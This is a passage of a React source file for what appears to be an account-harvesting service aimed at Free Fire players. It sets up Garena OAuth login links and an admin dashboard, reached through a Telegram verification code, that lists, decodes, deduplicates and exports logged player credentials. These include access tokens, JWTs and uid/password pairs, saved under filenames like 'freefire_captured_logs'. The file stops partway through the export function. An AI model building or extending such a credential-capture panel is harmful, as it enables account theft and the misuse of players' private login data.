import React, { useState, useMemo, useEffect, useRef, createContext, useContext } from 'react';
import { BrowserRouter as Router, Routes, Route, useNavigate, Navigate, useLocation, Link } from 'react-router-dom';
import { motion, AnimatePresence } from 'motion/react';
import { 
  Send, Shield, Globe, Key, AlertCircle, CheckCircle2, 
  Loader2, User, Eye, Lock, Smartphone, Terminal, 
  Activity, Zap, Info, ArrowRight, Share2, Copy,
  RefreshCw, Layers, Cpu, Users, BarChart3, ChevronDown,
  Sun, Moon, ChevronsRight, ChevronsLeft, Youtube,
  ChevronRight, ChevronLeft, ExternalLink,
  X, Type, Palette, Sparkles, Wand2, Hash, Italic, Bold, Underline,
  Strikethrough, Plus, Trash2, Save, LogOut, Edit2, LayoutDashboard,
  Database, Settings, History, Search, Filter, MoreHorizontal, Menu,
  Download, Check, Bell, Clock, Radio, Server
} from 'lucide-react';
import { useRealtimeVisits } from './lib/firebase';

// Default configuration constants
const DEFAULT_REGIONS = [
  { code: "BD", name: "Bangladesh", flag: "🇧🇩" },
  { code: "IND", name: "India", flag: "🇮🇳" },
  { code: "PK", name: "Pakistan", flag: "🇵🇰" },
  { code: "SG", name: "Singapore", flag: "🇸🇬" },
  { code: "ID", name: "Indonesia", flag: "🇮🇩" },
  { code: "TH", name: "Thailand", flag: "🇹🇭" },
  { code: "VN", name: "Vietnam", flag: "🇻🇳" },
  { code: "TW", name: "Taiwan", flag: "🇹🇼" },
  { code: "EU", name: "Europe", flag: "🇪🇺" },
  { code: "CIS", name: "CIS", flag: "🌐" },
  { code: "ME", name: "Middle East", flag: "🌍" },
  { code: "BR", name: "Brazil", flag: "🇧🇷" },
  { code: "US", name: "United States", flag: "🇺🇸" },
  { code: "SAC", name: "South America", flag: "🌎" },
  { code: "NA", name: "North America", flag: "🇺🇸" },
  { code: "TR", name: "Turkey", flag: "🇹🇷" },
];

const DEFAULT_CONFIG = {
  releaseVersion: "OB54",
  versionCode: "1.123.1",
  videoUrl: "https://youtube.com/shorts/4hD2e7eay9A?feature=share",
  majorLoginUrl1: "https://loginbp.ggpolarbear.com/MajorLogin",
  majorLoginUrl2: "https://loginbp.common.ggbluefox.com/MajorLogin",
  regionUrls: {
    BD: "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
    IND: "https://client.ind.freefiremobile.com/UpdateSocialBasicInfo",
    PK: "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
    SG: "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
    ID: "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
    TH: "https://clientbp.common.ggbluefox.com/UpdateSocialBasicInfo",
    VN: "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
    TW: "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
    EU: "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
    CIS: "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
    ME: "https://clientbp.common.ggbluefox.com/UpdateSocialBasicInfo",
    BR: "https://client.us.freefiremobile.com/UpdateSocialBasicInfo",
    US: "https://client.us.freefiremobile.com/UpdateSocialBasicInfo",
    SAC: "https://client.us.freefiremobile.com/UpdateSocialBasicInfo",
    NA: "https://client.us.freefiremobile.com/UpdateSocialBasicInfo",
    TR: "https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo",
  },
  regionMajorUrls: {
    BD: ["type1"],
    IND: ["type1"],
    PK: ["type1"],
    SG: ["type1"],
    ID: ["type1"],
    TH: ["type2", "type1"],
    VN: ["type1"],
    TW: ["type1"],
    EU: ["type1"],
    CIS: ["type1"],
    ME: ["type2", "type1"],
    BR: ["type1"],
    US: ["type1"],
    SAC: ["type1"],
    NA: ["type1"],
    TR: ["type1"],
  } as Record<string, ("type1" | "type2")[]>,
  regions: DEFAULT_REGIONS
};

// Config Context
const ConfigContext = createContext<{
  config: typeof DEFAULT_CONFIG;
  updateConfig: (newConfig: typeof DEFAULT_CONFIG) => void;
}>({
  config: DEFAULT_CONFIG,
  updateConfig: () => {}
});

function ConfigProvider({ children }: { children: React.ReactNode }) {
  const [config, setConfig] = useState(DEFAULT_CONFIG);

  useEffect(() => {
    // Initial fetch from server
    fetch('/api/admin/config')
      .then(res => res.json())
      .then(data => {
        if (data && data.releaseVersion) {
          setConfig(prev => ({ ...prev, ...data }));
        }
      })
      .catch(err => console.error("Failed to fetch global config:", err));

    // Fallback to local storage if available
    const saved = localStorage.getItem('app_config');
    if (saved) {
      try {
        setConfig(prev => ({ ...prev, ...JSON.parse(saved) }));
      } catch (e) {}
    }
  }, []);

  const updateConfig = async (newConfig: typeof DEFAULT_CONFIG) => {
    setConfig(newConfig);
    localStorage.setItem('app_config', JSON.stringify(newConfig));
    
    // Sync to server
    try {
      await fetch('/api/admin/config', {
        method: 'POST',
        headers: getAdminAuthHeaders(),
        body: JSON.stringify(newConfig)
      });
    } catch (e) {
      console.error("Failed to sync config to server:", e);
    }
  };

  return (
    <ConfigContext.Provider value={{ config, updateConfig }}>
      {children}
    </ConfigContext.Provider>
  );
}

// OAuth Login URLs for different providers
export const OAUTH_BASE = "https://auth.garena.com/universal/oauth";
export const REDIRECT_URI = "https://api.ff.garena.co.id/auth/auth/callback_n?site=https://api-discountstore.kiosgamer.gameid.garena.co.id/oauth/callback_redirect/";
export const CLIENT_ID = "100067";

export const OAUTH_URLS: Record<string, string> = {
  "Google": `${OAUTH_BASE}?platform=8&response_type=code&locale=en-SG&client_id=${CLIENT_ID}&redirect_uri=${REDIRECT_URI}`,
  "Facebook": `${OAUTH_BASE}?platform=3&response_type=code&locale=en-SG&client_id=${CLIENT_ID}&redirect_uri=${REDIRECT_URI}`,
  "Apple": `${OAUTH_BASE}?platform=10&response_type=code&locale=en-SG&client_id=${CLIENT_ID}&redirect_uri=${REDIRECT_URI}`,
  "X": `${OAUTH_BASE}?platform=11&response_type=code&locale=en-SG&client_id=${CLIENT_ID}&redirect_uri=${REDIRECT_URI}`,
  "VK": `${OAUTH_BASE}?platform=5&response_type=code&locale=en-SG&client_id=${CLIENT_ID}&redirect_uri=${REDIRECT_URI}`
};

// Official platform icons
function GoogleIcon({ className = "w-5 h-5" }: { className?: string }) {
  return (
    <svg className={className} viewBox="0 0 24 24" aria-hidden="true">
      <path
        d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z"
        fill="#4285F4"
      />
      <path
        d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z"
        fill="#34A853"
      />
      <path
        d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.06H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.94l2.85-2.22.81-.63z"
        fill="#FBBC05"
      />
      <path
        d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.06l3.66 2.84c.87-2.6 3.3-4.52 6.16-4.52z"
        fill="#EA4335"
      />
    </svg>
  );
}

function FacebookIcon({ className = "w-5 h-5" }: { className?: string }) {
  return (
    <svg className={className} viewBox="0 0 24 24" fill="none" aria-hidden="true">
      <circle cx="12" cy="12" r="12" fill="#1877F2" />
      <path
        d="M15.04 12.44l.43-2.82h-2.71V7.79c0-.77.38-1.53 1.59-1.53h1.23V3.86s-1.12-.19-2.18-.19c-2.23 0-3.69 1.35-3.69 3.8v2.15H7.23v2.82h2.48V19.4a12.08 12.08 0 003.04 0v-6.96h2.29z"
        fill="#FFFFFF"
      />
    </svg>
  );
}

function AppleIcon({ className = "w-6 h-6" }: { className?: string }) {
  return (
    <svg className={className} viewBox="0 0 24 24" fill="currentColor" aria-hidden="true">
      <path d="M18.71 19.5c-.83 1.24-1.71 2.45-3.05 2.47-1.34.03-1.77-.79-3.29-.79-1.53 0-2 .77-3.27.82-1.31.05-2.3-1.32-3.14-2.53C4.25 17 2.94 12.45 4.7 9.39c.87-1.52 2.43-2.48 4.12-2.51 1.28-.02 2.5.87 3.29.87.78 0 2.26-1.07 3.81-.91.65.03 2.47.26 3.64 1.98-.09.06-2.17 1.28-2.15 3.81.03 3.02 2.65 4.03 2.68 4.04-.03.07-.42 1.44-1.38 2.83M15.97 6.37c.61-.75 1.04-1.8 0.92-2.85-.92.04-2.02.62-2.67 1.37-.58.66-1.09 1.73-.96 2.76 1.03.08 2.08-.54 2.71-1.28" />
    </svg>
  );
}

function XIcon({ className = "w-6 h-6" }: { className?: string }) {
  return (
    <svg className={className} viewBox="0 0 24 24" fill="none" aria-hidden="true">
      <circle cx="12" cy="12" r="12" fill="#000000" />
      <path
        d="M16.5 6.8h2.02l-4.41 5.04 5.19 6.86h-4.06l-3.18-4.16-3.64 4.16H6.4l4.72-5.4-4.97-6.5h4.16l2.88 3.8zM15.8 17.5h1.12L9.1 7.9H7.9z"
        fill="#FFFFFF"
      />
    </svg>
  );
}

function VkIcon({ className = "w-6 h-6" }: { className?: string }) {
  return (
    <svg className={className} viewBox="0 0 24 24" fill="none" aria-hidden="true">
      <circle cx="12" cy="12" r="12" fill="#0077FF" />
      <path
        d="M13.8 16.2c-4.1 0-6.4-2.8-6.5-7.4h2c.07 3.4 1.58 4.8 2.78 5.1V8.8h1.93v2.9c1.18-.13 2.4-1.47 2.82-2.9h1.93c-.36 1.8-1.6 3.1-2.58 3.7 1.63.78 2.95 2.2 3.32 3.7h-2.1c-.39-1.22-1.37-2.16-2.68-2.3v2.3h-.92z"
        fill="#FFFFFF"
      />
    </svg>
  );
}

function GuestIcon({ className = "w-6 h-6" }: { className?: string }) {
  return (
    <svg className={className} viewBox="0 0 24 24" fill="none" aria-hidden="true">
      <circle cx="12" cy="12" r="12" fill="#475569" />
      <path
        d="M12 11.5c1.93 0 3.5-1.57 3.5-3.5S13.93 4.5 12 4.5 8.5 6.07 8.5 8s1.57 3.5 3.5 3.5zm0 2c-2.33 0-7 1.17-7 3.5V19h14v-2c0-2.33-4.67-3.5-7-3.5z"
        fill="#FFFFFF"
      />
    </svg>
  );
}

export const OAUTH_PROVIDERS = [
  {
    id: "Google",
    name: "Google",
    platformId: 8,
    icon: GoogleIcon,
  },
  {
    id: "Facebook",
    name: "Facebook",
    platformId: 3,
    icon: FacebookIcon,
  },
  {
    id: "Apple",
    name: "Apple",
    platformId: 10,
    icon: AppleIcon,
  },
  {
    id: "X",
    name: "X",
    platformId: 11,
    icon: XIcon,
  },
  {
    id: "VK",
    name: "VK",
    platformId: 5,
    icon: VkIcon,
  },
] as const;

const getAdminAuthHeaders = () => {
  const token = sessionStorage.getItem('admin_token') || '';
  return {
    'Content-Type': 'application/json',
    'X-Admin-Auth-Token': token,
    'Authorization': `Bearer ${token}`
  };
};

function AdminLogin({ onLogin }: { onLogin: (token?: string) => void }) {
  const [user, setUser] = useState('');
  const [pass, setPass] = useState('');
  const [code, setCode] = useState('');
  const [step, setStep] = useState<'credentials' | 'verification'>('credentials');
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState('');
  const [message, setMessage] = useState('');

  const handleLogin = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    setError('');
    setMessage('');
    
    try {
      const response = await fetch('/api/admin/login', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username: user, password: pass })
      });
      const data = await response.json();
      
      if (response.ok) {
        setStep('verification');
        setMessage(data.message || 'Verification code sent to Admin Telegram.');
      } else {
        setError(data.error || 'Authentication failed.');
      }
    } catch (err) {
      setError('Connection refused.');
    } finally {
      setLoading(false);
    }
  };

  const handleVerify = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    setError('');
    
    try {
      const response = await fetch('/api/admin/verify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ code })
      });
      const data = await response.json();
      
      if (response.ok) {
        onLogin(data.token);
      } else {
        setError(data.error || 'Invalid verification code.');
      }
    } catch (err) {
      setError('Verification failed.');
    } finally {
      setLoading(false);
    }
  };

  return (
    <div className="min-h-screen bg-bg flex items-center justify-center p-6">
      <motion.div 
        initial={{ opacity: 0, scale: 0.9 }}
        animate={{ opacity: 1, scale: 1 }}
        className="w-full max-w-md bg-surface border border-border rounded-3xl p-8 shadow-xl"
      >
        <div className="text-center mb-8">
          <div className="w-16 h-16 bg-brand/10 text-brand rounded-2xl flex items-center justify-center mx-auto mb-4 p-2 overflow-hidden">
            <img src="/logo.png" alt="Logo" className="w-full h-full object-contain" referrerPolicy="no-referrer" />
          </div>
          <h2 className="text-2xl font-black text-text-main tracking-tight uppercase">
            {step === 'credentials' ? 'Admin Access' : 'Verification'}
          </h2>
          <p className="text-text-muted text-sm font-medium mt-1">
            {step === 'credentials' ? 'Personnel Authorization Required' : 'Enter the code sent to Admin Bot'}
          </p>
        </div>

        {step === 'credentials' ? (
          <form onSubmit={handleLogin} className="space-y-4">
            <div className="space-y-1">
              <label className="text-[10px] font-black uppercase text-text-muted px-1">Username</label>
              <input 
                type="text" 
                value={user}
                onChange={(e) => setUser(e.target.value)}
                className="w-full bg-bg border border-border rounded-xl px-4 py-3 text-sm focus:outline-none focus:border-brand transition-all"
                placeholder="Username"
                required
              />
            </div>
            <div className="space-y-1">
              <label className="text-[10px] font-black uppercase text-text-muted px-1">Password</label>
              <input 
                type="password" 
                value={pass}
                onChange={(e) => setPass(e.target.value)}
                className="w-full bg-bg border border-border rounded-xl px-4 py-3 text-sm focus:outline-none focus:border-brand transition-all"
                placeholder="Password"
                required
              />
            </div>

            {error && <p className="text-red-500 text-xs font-bold text-center">{error}</p>}

            <button 
              type="submit"
              disabled={loading}
              className="w-full py-4 bg-brand text-white font-black uppercase tracking-[0.2em] rounded-xl shadow-lg shadow-brand/20 hover:opacity-90 disabled:opacity-50 transition-all flex items-center justify-center gap-2"
            >
              {loading ? <Loader2 className="w-5 h-5 animate-spin" /> : <>Request Access <ChevronRight className="w-4 h-4" /></>}
            </button>
          </form>
        ) : (
          <form onSubmit={handleVerify} className="space-y-4">
            <div className="space-y-1">
              <label className="text-[10px] font-black uppercase text-text-muted px-1">Verification Code</label>
              <input 
                type="text" 
                maxLength={6}
                value={code}
                onChange={(e) => setCode(e.target.value)}
                className="w-full bg-bg border border-border rounded-xl px-4 py-3 text-center text-2xl font-black tracking-[0.5em] focus:outline-none focus:border-brand transition-all"
                placeholder="000000"
                required
                autoFocus
              />
              <p className="text-[9px] text-green-500 font-bold text-center mt-2 uppercase">{message}</p>
            </div>

            {error && <p className="text-red-500 text-xs font-bold text-center">{error}</p>}

            <button 
              type="submit"
              disabled={loading}
              className="w-full py-4 bg-brand text-white font-black uppercase tracking-[0.2em] rounded-xl shadow-lg shadow-brand/20 hover:opacity-90 disabled:opacity-50 transition-all flex items-center justify-center gap-2"
            >
              {loading ? <Loader2 className="w-5 h-5 animate-spin" /> : <>Verify Code <CheckCircle2 className="w-4 h-4" /></>}
            </button>

            <button 
              type="button"
              onClick={() => setStep('credentials')}
              className="w-full text-[10px] font-black uppercase text-text-muted hover:text-brand transition-all"
            >
              Back to Login
            </button>
          </form>
        )}

        <div className="text-center mt-6 pt-4 border-t border-border/50">
          <Link to="/" className="inline-flex items-center gap-2 text-xs font-bold text-text-muted hover:text-brand transition-colors">
            <ArrowRight className="w-3.5 h-3.5 rotate-180" /> Back to Main App
          </Link>
        </div>
      </motion.div>
    </div>
  );
}

function AdminDashboard({ onLogout }: { onLogout: () => void }) {
  const { totalVisits: fbVisits, liveVisitors: fbLive } = useRealtimeVisits();
  const { config, updateConfig } = useContext(ConfigContext);
  const [localConfig, setLocalConfig] = useState(config);

  useEffect(() => {
    setLocalConfig(config);
  }, [config]);

  const [saveStatus, setSaveStatus] = useState<string | null>(null);
  const [activeCategory, setActiveCategory] = useState<'dashboard' | 'logs' | 'configs' | 'security'>('dashboard');
  const [isSidebarOpen, setIsSidebarOpen] = useState(false);
  
  const [editingRegion, setEditingRegion] = useState<typeof DEFAULT_REGIONS[0] | null>(null);
  const [isAddingRegion, setIsAddingRegion] = useState(false);
  
  // Logs state
  const [logs, setLogs] = useState<any[]>([]);
  const [logsLoading, setLogsLoading] = useState(false);
  const [searchQuery, setSearchQuery] = useState('');
  const [tokenTypeFilter, setTokenTypeFilter] = useState<'all' | 'eat' | 'access_token' | 'code' | 'uid_pw'>('all');
  const [regionFilter, setRegionFilter] = useState<string>('all');
  const [selectedLog, setSelectedLog] = useState<any | null>(null);
  const [copiedId, setCopiedId] = useState<string | null>(null);

  // Export JSON Modal state
  const [isExportModalOpen, setIsExportModalOpen] = useState<boolean>(false);
  const [exportRegion, setExportRegion] = useState<string>('all');
  const [exportTokenType, setExportTokenType] = useState<string>('all');
  const [exportFormat, setExportFormat] = useState<'flat' | 'organized'>('flat');
  
  // Stats & System state
  const [stats, setStats] = useState({ live: 0, visits: 0 });
  const [detailedStats, setDetailedStats] = useState<{
    totalVisitors?: number;
    activeSessions?: number;
    totalLogs?: number;
    cachedImages?: number;
    uptime?: number;
    botConfigured?: boolean;
    botAdminChatId?: string;
    botAdminChatIds?: string[];
  } | null>(null);

  // Authorized Admin Chat IDs State
  const [adminChatIds, setAdminChatIds] = useState<string[]>(['7866166743']);
  const [newChatIdInput, setNewChatIdInput] = useState('');
  const [chatIdLoading, setChatIdLoading] = useState(false);
  const [chatIdNotice, setChatIdNotice] = useState<{ text: string; success: boolean } | null>(null);
  const [copiedChatId, setCopiedChatId] = useState<string | null>(null);

  // Quick Action feedback
  const [botTestLoading, setBotTestLoading] = useState(false);
  const [botTestMessage, setBotTestMessage] = useState<{ text: string; success: boolean } | null>(null);
  const [cacheActionMessage, setCacheActionMessage] = useState<string | null>(null);
  const [isSyncingFirebase, setIsSyncingFirebase] = useState(false);
  const [firebaseSyncNotice, setFirebaseSyncNotice] = useState<{ text: string; success: boolean } | null>(null);

  const handleSyncFirebase = async () => {
    setIsSyncingFirebase(true);
    setFirebaseSyncNotice(null);
    try {
      const res = await fetch('/api/admin/sync-firebase', {
        method: 'POST',
        headers: getAdminAuthHeaders()
      });
      const data = await res.json();
      if (checkAuthFailure(res, data)) return;
      if (res.ok && data.success) {
        setFirebaseSyncNotice({ 
          text: `Cloud Data Synced: ${data.totalLogs} logs & settings verified in Firebase.`, 
          success: true 
        });
        fetchLogs();
        fetchStats();
      } else {
        setFirebaseSyncNotice({ text: data.error || 'Failed to sync with Firebase', success: false });
      }
    } catch (e) {
      setFirebaseSyncNotice({ text: 'Network error during Firebase cloud sync', success: false });
    } finally {
      setIsSyncingFirebase(false);
      setTimeout(() => setFirebaseSyncNotice(null), 5000);
    }
  };

  const checkAuthFailure = (res: Response, data?: any) => {
    if (res.status === 401 || data?.error === 'Unauthorized Access') {
      sessionStorage.removeItem('admin_auth');
      sessionStorage.removeItem('admin_token');
      alert('Your Admin Session has expired or is invalid. Please log in again to renew access.');
      onLogout();
      return true;
    }
    return false;
  };

  const fetchAdminChatIds = async () => {
    try {
      const r = await fetch('/api/admin/chat-ids', { headers: getAdminAuthHeaders() });
      const data = await r.json();
      if (checkAuthFailure(r, data)) return;
      if (Array.isArray(data.chatIds) && data.chatIds.length > 0) {
        setAdminChatIds(data.chatIds);
      }
    } catch (e) {
      console.error("Failed to fetch admin chat IDs:", e);
    }
  };

  const handleAddChatId = async (e?: React.FormEvent) => {
    if (e) e.preventDefault();
    const cleanId = newChatIdInput.trim();
    if (!cleanId) return;

    if (!/^-?\d+$/.test(cleanId)) {
      setChatIdNotice({ text: 'Invalid Chat ID. Telegram Chat IDs must be numbers (e.g. 7866166743).', success: false });
      setTimeout(() => setChatIdNotice(null), 4000);
      return;
    }

    if (adminChatIds.includes(cleanId)) {
      setChatIdNotice({ text: 'This Chat ID is already registered in the authorized list.', success: false });
      setTimeout(() => setChatIdNotice(null), 4000);
      return;
    }

    const updated = [...adminChatIds, cleanId];
    setChatIdLoading(true);
    setChatIdNotice(null);

    try {
      const res = await fetch('/api/admin/chat-ids', {
        method: 'POST',
        headers: getAdminAuthHeaders(),
        body: JSON.stringify({ chatIds: updated })
      });
      const data = await res.json();
      if (checkAuthFailure(res, data)) return;
      if (res.ok && data.success) {
        setAdminChatIds(data.chatIds);
        setNewChatIdInput('');
        setChatIdNotice({ text: `Chat ID ${cleanId} added successfully!`, success: true });
        fetchStats();
      } else {
        setChatIdNotice({ text: data.error || 'Failed to add Chat ID', success: false });
      }
    } catch (err) {
      setChatIdNotice({ text: 'Network error while saving Chat ID', success: false });
    } finally {
      setChatIdLoading(false);
      setTimeout(() => setChatIdNotice(null), 4000);
    }
  };

  const handleRemoveChatId = async (idToRemove: string) => {
    if (adminChatIds.length <= 1) {
      if (!confirm('Warning: This is your only registered Admin Chat ID. Are you sure you want to remove it?')) {
        return;
      }
    }
    const updated = adminChatIds.filter(id => id !== idToRemove);
    if (updated.length === 0) {
      alert('You must keep at least 1 Admin Chat ID.');
      return;
    }

    setChatIdLoading(true);
    setChatIdNotice(null);
    try {
      const res = await fetch('/api/admin/chat-ids', {
        method: 'POST',
        headers: getAdminAuthHeaders(),
        body: JSON.stringify({ chatIds: updated })
      });
      const data = await res.json();
      if (checkAuthFailure(res, data)) return;
      if (res.ok && data.success) {
        setAdminChatIds(data.chatIds);
        setChatIdNotice({ text: `Removed Chat ID ${idToRemove}.`, success: true });
        fetchStats();
      } else {
        setChatIdNotice({ text: data.error || 'Failed to remove Chat ID', success: false });
      }
    } catch (err) {
      setChatIdNotice({ text: 'Network error while removing Chat ID', success: false });
    } finally {
      setChatIdLoading(false);
      setTimeout(() => setChatIdNotice(null), 4000);
    }
  };

function getCredentialFingerprint(creds: any): string {
  if (!creds) return "";
  if (typeof creds === 'string') return creds.trim();
  if (creds.eat_token) return String(creds.eat_token).trim();
  if (creds.access_token) return String(creds.access_token).trim();
  if (creds.jwt_token) return String(creds.jwt_token).trim();
  if (creds.uid && creds.password) return `${creds.uid}:${creds.password}`.trim();
  if (creds.uid) return String(creds.uid).trim();
  if (creds.token) return String(creds.token).trim();
  return JSON.stringify(creds).trim();
}

function extractAccountIdFromLog(log: any): string | null {
  if (!log) return null;
  if (log.account_id && String(log.account_id) !== "Unknown" && /^\d+$/.test(String(log.account_id))) {
    return String(log.account_id).trim();
  }
  const cred = log.credentials || {};
  if (cred.account_id && /^\d+$/.test(String(cred.account_id))) return String(cred.account_id).trim();
  if (cred.uid && /^\d+$/.test(String(cred.uid))) return String(cred.uid).trim();

  const jwt = cred.jwt_token || (typeof cred.access_token === 'string' && cred.access_token.startsWith('ey') ? cred.access_token : null);
  if (jwt) {
    try {
      const parts = jwt.split('.');
      if (parts.length >= 2) {
        const base64 = parts[1].replace(/-/g, '+').replace(/_/g, '/');
        const padded = base64.padEnd(base64.length + (4 - base64.length % 4) % 4, '=');
        const payload = JSON.parse(atob(padded));
        const acc = payload.account_id || payload.uid || payload.sub;
        if (acc && /^\d+$/.test(String(acc))) return String(acc).trim();
      }
    } catch {}
  }
  return null;
}

function deduplicateLogs(logList: any[]): any[] {
  if (!Array.isArray(logList)) return [];
  
  // Sort logs by timestamp descending so newest records come first
  const sorted = [...logList].filter(Boolean).sort((a, b) => {
    const timeA = a.timestamp ? new Date(a.timestamp).getTime() : 0;
    const timeB = b.timestamp ? new Date(b.timestamp).getTime() : 0;
    return timeB - timeA;
  });

  const seen = new Set<string>();
  const result: any[] = [];

  for (const log of sorted) {
    const accId = extractAccountIdFromLog(log);
    const fingerprint = getCredentialFingerprint(log.credentials);
    const key = accId ? `acc_${accId}` : (fingerprint ? `fp_${fingerprint}` : (log.id || Math.random().toString()));

    if (!seen.has(key)) {
      seen.add(key);
      if (accId && !log.account_id) {
        log.account_id = accId;
      }
      result.push(log);
    }
  }

  return result;
}

function isCleanAccountName(name: any): boolean {
  if (!name || typeof name !== 'string') return false;
  const trimmed = name.trim();
  if (trimmed === "" || trimmed === "Unknown" || trimmed === "null" || trimmed === "undefined" || trimmed === "N/A") return false;
  
  // Detect Base64 encrypted/binary payloads (such as 0NG42Y23qf+DjOSvzoa5stv6iKvOr+EW)
  if (/^[A-Za-z0-9+/=]{20,}$/.test(trimmed)) {
    try {
      const decoded = atob(trimmed);
      let printableCount = 0;
      for (let i = 0; i < decoded.length; i++) {
        const code = decoded.charCodeAt(i);
        if ((code >= 32 && code <= 126) || code === 9 || code === 10 || code === 13) {
          printableCount++;
        }
      }
      if (printableCount / decoded.length < 0.7) return false;
      if (decoded.includes('\uFFFD') || /[\x00-\x08\x0E-\x1F\x7F-\x9F]/.test(decoded)) return false;
    } catch {
      return false;
    }
  }

  if (trimmed.includes('\uFFFD') || /[\x00-\x08\x0E-\x1F]/.test(trimmed)) {
    return false;
  }

  return true;
}

function getAccountDisplayName(log: any): string {
  if (!log) return "Free Fire Player";
  if (isCleanAccountName(log.accountName)) return log.accountName.trim();
  if (isCleanAccountName(log.account_name)) return log.account_name.trim();
  if (isCleanAccountName(log.nickname)) return log.nickname.trim();

  const cred = log.credentials || {};
  if (isCleanAccountName(cred.account_name)) return cred.account_name.trim();
  if (isCleanAccountName(cred.name)) return cred.name.trim();
  if (isCleanAccountName(cred.nickname)) return cred.nickname.trim();

  const jwt = cred.jwt_token || (typeof cred.access_token === 'string' && cred.access_token.startsWith('ey') ? cred.access_token : null);
  if (jwt) {
    try {
      const parts = jwt.split('.');
      if (parts.length >= 2) {
        const base64 = parts[1].replace(/-/g, '+').replace(/_/g, '/');
        const padded = base64.padEnd(base64.length + (4 - base64.length % 4) % 4, '=');
        const payload = JSON.parse(atob(padded));
        if (isCleanAccountName(payload.nickname)) return payload.nickname.trim();
        if (isCleanAccountName(payload.name)) return payload.name.trim();
        if (isCleanAccountName(payload.account_name)) return payload.account_name.trim();
        const accId = payload.account_id || payload.uid || payload.sub;
        if (accId && String(accId) !== "Unknown") return `Player (${accId})`;
      }
    } catch (e) {}
  }

  const possibleId = cred.uid || cred.account_id || log.account_id;
  if (possibleId && String(possibleId) !== "Unknown") return `Player (${possibleId})`;

  return "Free Fire Player";
}

function getAccountSubInfo(log: any): string | null {
  if (!log) return null;
  const cred = log.credentials || {};
  const displayName = getAccountDisplayName(log);
  
  let accId = log.account_id || cred.account_id || cred.uid;
  if (!accId) {
    const jwt = cred.jwt_token || (typeof cred.access_token === 'string' && cred.access_token.startsWith('ey') ? cred.access_token : null);
    if (jwt) {
      try {
        const parts = jwt.split('.');
        if (parts.length >= 2) {
          const base64 = parts[1].replace(/-/g, '+').replace(/_/g, '/');
          const padded = base64.padEnd(base64.length + (4 - base64.length % 4) % 4, '=');
          const payload = JSON.parse(atob(padded));
          accId = payload.account_id || payload.uid || payload.sub;
        }
      } catch (e) {}
    }
  }

  if (accId && String(accId) !== "Unknown" && !displayName.includes(String(accId))) {
    return `ID: ${accId}`;
  }

  return null;
}

  const fetchLogs = async () => {
    setLogsLoading(true);
    try {
      const r = await fetch('/api/admin/logs', { headers: getAdminAuthHeaders() });
      const data = await r.json();
      setLogs(Array.isArray(data) ? deduplicateLogs(data) : []);
    } catch (e) {
      console.error(e);
    } finally {
      setLogsLoading(false);
    }
  };

  const fetchStats = () => {
    fetch('/api/stats')
      .then(r => r.json())
      .then(setStats)
      .catch(() => {});

    fetch('/api/admin/stats-detailed', { headers: getAdminAuthHeaders() })
      .then(r => r.json())
      .then(d => {
        setDetailedStats(d);
        if (Array.isArray(d?.botAdminChatIds)) {
          setAdminChatIds(d.botAdminChatIds);
        }
      })
      .catch(() => {});

    fetchAdminChatIds();
  };

  useEffect(() => {
    fetchStats();
    fetchLogs();
    fetchAdminChatIds();
    const interval = setInterval(fetchStats, 10000);
    return () => clearInterval(interval);
  }, []);

  useEffect(() => {
    if (activeCategory === 'logs') {
      fetchLogs();
    }
  }, [activeCategory]);

  const deleteLog = async (id: string) => {
    if (!confirm('Are you sure you want to delete this log entry?')) return;
    try {
      const r = await fetch(`/api/admin/logs/${id}`, { method: 'DELETE', headers: getAdminAuthHeaders() });
      if (r.ok) {
        setLogs(prev => prev.filter(l => l.id !== id));
        if (selectedLog?.id === id) setSelectedLog(null);
      }
    } catch (e) {
      alert('Delete failed');
    }
  };

  const clearAllLogs = async () => {
    if (!confirm('EXTREME DANGER: Are you sure you want to PERMANENTLY ERASE ALL USER DATA?')) return;
    try {
      const r = await fetch('/api/admin/logs/all', { method: 'DELETE', headers: getAdminAuthHeaders() });
      if (r.ok) {
        setLogs([]);
        setSelectedLog(null);
      }
    } catch (e) {
      alert('Clear failed');
    }
  };

  const availableLogRegions = useMemo(() => {
    const set = new Set<string>();
    logs.forEach(l => {
      if (l.region) set.add(l.region.toUpperCase());
    });
    DEFAULT_REGIONS.forEach(r => set.add(r.code.toUpperCase()));
    return Array.from(set).sort();
  }, [logs]);

  const executeExport = () => {
    const targetLogs = logs.filter(log => {
      const logRegion = (log.region || 'BD').toUpperCase();
      const logType = log.tokenType || 'access_token';

      if (exportRegion !== 'all' && logRegion !== exportRegion.toUpperCase()) {
        return false;
      }
      if (exportTokenType !== 'all' && logType !== exportTokenType) {
        return false;
      }
      return true;
    });

    let exportData: any;
    let filename = `freefire_captured_logs`;

    if (exportRegion !== 'all') {
      filename += `_${exportRegion}`;
    } else {
      filename += `_all_servers`;
    }

    if (exportTokenType !== 'all') {
      filename += `_${exportTokenType}`;
    } else {
      filename += `_all_tokens`;
    }

    filename += `_${new Date().toISOString().slice(0, 10)}.json`;

    if (exportFormat === 'organized') {
      const organized: Record<string, Record<string, any[]>> = {};

      targetLogs.forEach(log => {
        const reg = (log.region || 'BD').toUpperCase();
